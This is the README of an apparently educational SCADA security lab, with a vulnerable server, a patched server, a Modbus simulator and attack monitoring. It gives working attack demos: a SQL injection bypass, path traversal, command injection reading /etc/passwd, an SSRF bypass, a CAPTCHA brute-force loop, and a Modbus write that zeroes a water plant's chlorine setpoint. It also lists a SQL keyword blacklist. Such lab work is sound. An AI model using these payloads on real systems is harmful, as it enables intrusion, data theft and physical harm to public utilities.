# SCADA Security Project - Task 1 & Task 2
## 📋 Proje Yapısı

```
PLCSIM/
├── scada.html              # Ana SCADA HMI arayüzü (değiştirilmedi)
├── requirements.txt        # Python bağımlılıkları
├── vuln/                   # Zafiyetli SCADA sunucusu
│   └── app.py             # Tüm güvenlik açıkları içeren sunucu
├── patched/                # Güvenli SCADA sunucusu
│   └── app.py             # Tüm açıklar düzeltilmiş sunucu
├── modbus_sim/             # Modbus TCP simülatörü
│   └── modbus_server.py   # PLC simülatörü
└── monitor/                # Güvenlik izleme sistemi
    └── monitor.py         # Saldırı izleme dashboard'u
```

## 🚀 Kurulum

### 1. Bağımlılıkları Yükleyin

```bash
pip install -r requirements.txt
```

### 2. Servisleri Başlatın

**Terminal 1: Modbus Simulator**
```bash
cd modbus_sim
python modbus_server.py
```
Modbus server `0.0.0.0:502` üzerinde çalışacak.

**Terminal 2: Monitoring System**
```bash
cd monitor
python monitor.py
```
Monitoring dashboard `http://localhost:5002` adresinde açılacak.

**Terminal 3: Vulnerable SCADA Server**
```bash
cd vuln
python app.py
```
Vulnerable server `http://localhost:5001` adresinde çalışacak.

**Terminal 4: Patched SCADA Server**
```bash
cd patched
python app.py
```
Patched server `http://localhost:5003` adresinde çalışacak.

## 🎯 Task 1: Unauthorized Write Access to PLC

### Senaryo
Su arıtma SCADA sisteminde klor dozaj kontrolcüsüne yetkisiz yazma erişimi.

### Saldırı Adımları

#### Step 1: İlk Erişim
1. **Default Credentials** (`/login-default`)
   - URL: `http://localhost:5001/login-default`
   - Credentials: `admin:admin123` (config.txt'den okunur)
   - Zafiyet: Düz metin şifreler, hardcoded credentials

2. **Weak Password Reset** (`/reset-weak`)
   - URL: `http://localhost:5001/reset-weak`
   - Zafiyet: Zayıf token (MD5), brute force'a açık
   - Token: `MD5(username + "reset")`

3. **No Account Lockout** (`/login-nosafe`)
   - URL: `http://localhost:5001/login-nosafe`
   - Zafiyet: Sınırsız deneme, verbose hata mesajları

4. **SQL Injection** (`/login-sqliblacklist`)
   - URL: `http://localhost:5001/login-sqliblacklist`
   - Zafiyet: Blacklist-based filtering (20+ keyword)
   - Bypass: `' OR '1'='1' --`
   - Blacklisted keywords: SELECT, UNION, OR, AND, INSERT, UPDATE, DELETE, DROP, CREATE, ALTER, EXEC, EXECUTE, SCRIPT, WHERE, FROM, TABLE, DATABASE, SCHEMA, INFORMATION_SCHEMA, SYSOBJECTS

#### Step 2: Modbus Keşfi
1. **Unauthenticated Scan** (`/discover-open`)
   - URL: `http://localhost:5001/discover-open`
   - Zafiyet: Kimlik doğrulama yok, port 502 taraması

2. **Info Disclosure** (`/diag-leak`)
   - URL: `http://localhost:5001/diag-leak`
   - Zafiyet: IP adresleri, Unit ID'ler, register map'ler sızdırılıyor

3. **Verbose Errors** (`/diag-verbose`)
   - URL: `http://localhost:5001/diag-verbose`
   - Zafiyet: Detaylı hata mesajları topoloji bilgisi veriyor

4. **SSRF Scan** (`/ssrf-scan`)
   - URL: `http://localhost:5001/ssrf-scan`
   - Zafiyet: Zayıf blacklist, internal network taraması
   - Bypass: `http://192.168.1.100:502`

#### Step 3: Yetkisiz Modbus Yazma
1. **Modbus Write** (`/modbus-write`)
   - URL: `http://localhost:5001/modbus-write`
   - Zafiyet: Kimlik doğrulama/authorization yok
   - Kritik Register: 40021 (Chlorine Setpoint)
   - Function Codes: FC6 (Write Single), FC16 (Write Multiple)

### Saldırı Demo
```bash
# 1. Login with default credentials
curl -X POST http://localhost:5001/login-default \
  -d "username=admin&password=admin123"

# 2. Discover Modbus devices
curl -X POST http://localhost:5001/discover-open \
  -d "ip_range=192.168.1.0/24"

# 3. Write to critical register (disable chlorine)
curl -X POST http://localhost:5001/modbus-write \
  -d "ip=192.168.1.100&register=40021&value=0&function_code=FC6"
```

## 🎯 Task 2: Unauthorized Read Access to PLC

### Senaryo
Akıllı üretim hattı SCADA sisteminden yetkisiz okuma erişimi.

### Ek Zafiyetler

1. **Weak CAPTCHA** (`/login-captcha`)
   - URL: `http://localhost:5001/login-captcha`
   - Zafiyet: Statik CAPTCHA (1234), 1000+ deneme mümkün

2. **Predictable Sessions** (`/session-info`)
   - URL: `http://localhost:5001/session-info`
   - Zafiyet: Session ID = MD5(username + secret_key)

3. **Path Traversal** (`/config-read`)
   - URL: `http://localhost:5001/config-read?file=../../config.txt`
   - Zafiyet: Directory traversal koruması yok

4. **Command Injection** (`/diag-cmd`)
   - URL: `http://localhost:5001/diag-cmd`
   - Zafiyet: Arbitrary command execution
   - Payload: `command=ping&target=192.168.1.100; cat /etc/passwd`

5. **SSRF Add Device** (`/add-device-ssrf`)
   - URL: `http://localhost:5001/add-device-ssrf`
   - Zafiyet: Blind SSRF, internal network scan

6. **Path Injection Logs** (`/log-export`)
   - URL: `http://localhost:5001/log-export?file=../../logs.txt`
   - Zafiyet: Log dosyalarından hassas IP'ler sızdırılıyor

7. **Modbus Read** (`/modbus-read`)
   - URL: `http://localhost:5001/modbus-read`
   - Zafiyet: Kimlik doğrulama yok
   - Function Codes: FC3, FC4, FC1, FC2
   - Sensitive Data: Temperature, Pressure, Thresholds, Safety interlocks

### Saldırı Demo
```bash
# 1. Brute force with weak CAPTCHA
for i in {1..1000}; do
  curl -X POST http://localhost:5001/login-captcha \
    -d "username=admin&password=guess$i&captcha=1234&captcha_token=token"
done

# 2. Read sensitive sensor data
curl -X POST http://localhost:5001/modbus-read \
  -d "ip=192.168.1.101&register=30001&function_code=FC3&count=4"

# 3. Read safety interlock states
curl -X POST http://localhost:5001/modbus-read \
  -d "ip=192.168.1.101&register=10001&function_code=FC2&count=2"
```

## 🛡️ Güvenlik Düzeltmeleri (Patched Version)

### Authentication & Authorization
- ✅ Password hashing (bcrypt)
- ✅ Account lockout (5 failed attempts = 15 min lock)
- ✅ Rate limiting (5 attempts per 5 minutes)
- ✅ Secure session IDs (secrets.token_urlsafe)
- ✅ Role-based access control (RBAC)

### Input Validation
- ✅ Parameterized queries (SQL injection önleme)
- ✅ Allowlist-based input validation
- ✅ Path traversal koruması (safe_path_join)
- ✅ Command injection önleme (allowlist commands)

### SSRF Protection
- ✅ IP allowlist (sadece izin verilen IP'ler)
- ✅ Port restrictions
- ✅ RFC 1918 private IP blocking

### Modbus Security
- ✅ Authentication required
- ✅ Authorization checks (device-level)
- ✅ Critical register protection (40021 read-only)
- ✅ FC16 blocked (sadece FC6 allowed)
- ✅ Value range validation

### Other Fixes
- ✅ Generic error messages
- ✅ Strong CAPTCHA tokens
- ✅ Secure password reset tokens
- ✅ Limited information disclosure

## 📊 Monitoring System

Monitoring dashboard: `http://localhost:5002`

### Özellikler
- Real-time attack logging
- Attack classification (SQLi, SSRF, Modbus, Brute Force, etc.)
- Statistics dashboard
- Endpoint-based tracking
- Result tracking (allowed/blocked)

### API Endpoints
- `GET /api/logs` - Get logs (with filters)
- `GET /api/stats` - Get statistics
- `GET /api/recent` - Get recent attacks

## 🧪 Penetration Testing

### Araçlar
- **Burp Suite**: HTTP proxy, request manipulation
- **OWASP ZAP**: Automated vulnerability scanning
- **SQLmap**: SQL injection testing
- **XSStrike**: XSS testing
- **Postman**: API testing
- **Nuclei**: Vulnerability scanning
- **Nikto**: Web server scanning

### Test Senaryoları

#### SQL Injection Test
```bash
sqlmap -u "http://localhost:5001/login-sqliblacklist" \
  --data="username=admin&password=test" \
  --batch --level=5
```

#### SSRF Test
```bash
# Burp Suite ile SSRF testi
# 1. /ssrf-scan endpoint'ine istek gönder
# 2. URL parametresini değiştir: http://192.168.1.100:502
# 3. Internal network'te Modbus cihazları keşfet
```

#### Modbus Write Test
```python
from pymodbus.client import ModbusTcpClient

client = ModbusTcpClient('192.168.1.100', port=502)
# Unauthorized write (vulnerable version)
result = client.write_register(40021, 0, unit=1)
print(result)
```

## 📝 Raporlama

### Vulnerability Report Template

1. **Vulnerability Description**
   - Type: SQL Injection
   - Severity: Critical
   - Location: `/login-sqliblacklist`

2. **Exploitation Steps**
   - Step 1: Access endpoint
   - Step 2: Bypass blacklist
   - Step 3: Execute SQL injection

3. **Impact**
   - Authentication bypass
   - Data exfiltration
   - System compromise

4. **Remediation**
   - Parameterized queries
   - Input validation
   - WAF implementation


